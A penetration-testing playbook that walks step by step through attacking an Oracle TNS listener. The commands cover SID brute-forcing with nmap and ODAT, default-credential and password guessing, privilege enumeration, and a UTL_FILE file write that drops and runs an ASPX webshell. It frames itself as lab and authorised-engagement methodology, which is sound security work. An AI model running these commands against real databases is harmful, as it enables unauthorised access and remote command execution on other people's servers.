> **Purpose:** Oracle TNS is a listener on 1521 that answers with a database SID before anyone authenticates. Default accounts (`scott/tiger`, `system/manager`) are still common in labs, and a `sysdba` login can read files or drop a webshell through `UTL_FILE`. The path is: fingerprint the listener, guess the SID, guess the credential, then use the database as a file-write primitive.

## Detect Oracle TNS

### Step 01 — Fingerprint the listener

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
sudo nmap -p1521 -sV --open <TARGET_IP>
nmap -p1521 --script oracle-sid-brute <TARGET_IP>
nmap -p1521 --script oracle-tns-version <TARGET_IP>
```

**Look for:** `1521/tcp open`, a TNS version banner, and any SID returned by the script.
**Decision:** a SID appears → Step 03. No SID but the port answers → Step 02.
**Next:** Step 02 or Step 03.
**Common mistake:** treating a closed 1521 as "no Oracle". The listener can run on 1522, 1526, or a custom port; check all open high ports.
**Evidence:** the listener banner and any SID the script returns.

## Enumerate

### Step 02 — Guess SIDs with ODAT

**Priority:** Core · **Run on:** Kali · **Status:** Documented

**Prerequisites:** ODAT (`odat.py`) is not installed on the audit host. Clone it from its project page and run it with `python3`; a valid SID is required before credentials can be tested.

```bash
./odat.py sidguesser -s <TARGET_IP>
./odat.py sidguesser -s <TARGET_IP> -p 1521
```

**Look for:** `Valid SID found` and the SID name (often `XE`, `ORCL`, or `XEPDB1`).
**Decision:** a SID returns → Step 03. Nothing returns → the listener may reject the probe, or a firewall allows only the real client; try from the pivot.
**Next:** Step 03.
**Common mistake:** spraying credentials before you have a SID. Every login needs `user/pass@host:port/SID`.
**Evidence:** the SID and the listener response.

## Anonymous access

### Step 03 — Test default credentials

**Priority:** Core · **Run on:** Kali · **Status:** Documented

**Prerequisites:** `sqlplus` (Oracle Instant Client) is not installed on the audit host. ODAT can test the same accounts without it.

```bash
sqlplus scott/tiger@<TARGET_IP>:1521/<DATABASE>
sqlplus system/manager@<TARGET_IP>:1521/<DATABASE>
sqlplus <USERNAME>/<PASSWORD>@<TARGET_IP>:1521/<DATABASE> as sysdba
./odat.py passwordguesser -s <TARGET_IP> -d <DATABASE>
./odat.py passwordguesser -s <TARGET_IP> -d <DATABASE> --accounts-file accounts.txt
```

**Look for:** a SQL prompt, `ORA-01017` (invalid credential), or `ORA-01031` (insufficient privileges).
**Decision:** login works → Step 04. `ORA-01017` for every default → the SID is right but the password is not; keep the SID and move on.
**Next:** Step 04.
**Common mistake:** reading `ORA-01031` as a bad password. It means the account authenticated but lacks the privilege you asked for.
**Evidence:** the SID, the account, and the exact Oracle error code.

### Step 04 — Enumerate the database

**Priority:** Core · **Run on:** Kali · **Status:** Documented

**Prerequisites:** a working Oracle account and a SQL client (`sqlplus` or ODAT's `sql` module).

```text
select * from v$version;
select name from v$database;
select username from dba_users;
select * from dba_role_privs where grantee = 'SCOTT';
select * from dba_sys_privs where grantee = 'SCOTT';
select * from dba_tables;
```

```bash
./odat.py sql -s <TARGET_IP> -d <DATABASE> -U <USERNAME> -P '<PASSWORD>' -s "select username from dba_users"
```

**Look for:** the database version, other accounts, `DBA` or `SYSDBA` grants, and application tables.
**Decision:** `SYSDBA` or `DBA` → Step 05. A normal account → dump its tables and look for credentials, then reuse them.
**Next:** Step 05 or credential reuse.
**Common mistake:** stopping at the login. The privilege query decides whether file upload is possible.
**Evidence:** the version, user list, and role grants.

## Exploit

### Step 05 — Run the ODAT audit

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** a reachable listener and ODAT. `all` performs several intrusive checks; confirm scope first.

```bash
./odat.py all -s <TARGET_IP>
```

**Look for:** a summary of valid SIDs, working credentials, and any module that reached code execution or file access.
**Decision:** a working pair and a privileged account → Step 06. Only a low-privilege account → go back to Step 04 and dump data.
**Next:** Step 06.
**Common mistake:** running `all` against a production listener. It is noisy and can trip monitoring; use the targeted modules on a real engagement.
**Evidence:** the ODAT output, especially the credential and privilege it found.

### Step 06 — Write a file through UTL_FILE

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** a `sysdba` connection, a writable directory on the target, and a webroot you can reach. Confirm the path exists before uploading.

```bash
echo "file write test" > testing.txt
./odat.py utlfile -s <TARGET_IP> -d <DATABASE> -U <USERNAME> -P '<PASSWORD>' --sysdba --putFile C:\inetpub\wwwroot testing.txt ./testing.txt
curl -sS "http://<TARGET_IP>/testing.txt"
```

**Look for:** the file served back over HTTP with your content.
**Decision:** read-back works → Step 07. `ORA-29280` → the directory path is wrong or not writable by Oracle.
**Next:** Step 07.
**Common mistake:** guessing the webroot. Confirm it from the web server or an error page first, and use a harmless text file for the test.
**Evidence:** the upload command, the HTTP response, and the remote path.

### Step 07 — Drop a webshell

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** the file-write primitive from Step 06 and a web server that executes the extension you upload. Only run this on a target you own.

```bash
./odat.py utlfile -s <TARGET_IP> -d <DATABASE> -U <USERNAME> -P '<PASSWORD>' --sysdba --putFile C:\inetpub\wwwroot shell.aspx ./shell.aspx
curl -sS "http://<TARGET_IP>/shell.aspx?cmd=whoami"
```

**Look for:** the `whoami` output in the HTTP response, often `nt authority\system` or the IIS application-pool identity.
**Decision:** command output returns → capture proof and stop. The file uploads but does not execute → the extension is not mapped; try `.asp`/`.php` only if the server supports it.
**Next:** local enumeration from the web account.
**Common mistake:** leaving the webshell on disk. Remove it after capturing proof when the scope allows.
**Evidence:** the upload, the URL, the command output, and the cleanup.

## Decision tree

| Finding | Do this | Do not |
| --- | --- | --- |
| 1521 open | Fingerprint the listener (Step 01) | Assume the default port only |
| No SID | `sidguesser` (Step 02) | Spray credentials without a SID |
| Default login fails | Keep the SID, try other defaults (Step 03) | Conclude the database is patched |
| `ORA-01031` | The account is valid but under-privileged (Step 04) | Treat it as a wrong password |
| `sysdba` works | UTL_FILE write (Steps 06-07) | Stop at the SQL prompt |
| Webroot unknown | Confirm it first | Blindly overwrite a file |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `ORA-12514` | Listener does not know the SID | Re-run `sidguesser`, confirm the service name |
| `ORA-12541` | No listener on that host/port | Rescan for the actual TNS port |
| `ORA-01017` | Wrong credential | Try defaults, then `passwordguesser` |
| `ORA-01031` | Authenticated, no privilege | Query roles; try `as sysdba` only if granted |
| `ORA-29280` | Invalid directory path | Confirm the path and Oracle's directory object |
| ODAT module fails | Missing dependency or wrong SID | Re-run `-h` for the module, confirm the SID |

## Evidence

- The listener port and TNS version.
- The SID and how it was found.
- The account and privilege that authenticated.
- The database version and role grants.
- For file write: the remote path, the HTTP read-back, and the webshell output.

## References

- `nmap --script-help oracle-sid-brute`.
- ODAT: <https://github.com/quentinhardy/odat>
- Oracle `UTL_FILE` documentation: <https://docs.oracle.com/en/database/oracle/oracle-database/19/arpls/UTL_FILE.html>

## Verification note

Commands were adapted from the private lotus-vault field notes. `sqlplus` and ODAT are not installed on the audit host, so every step that uses them is **Documented** and environment dependent. No listener was contacted. Steps 05–07 are intrusive or state-changing, marked **Advanced**, and must only run against an authorised lab target.
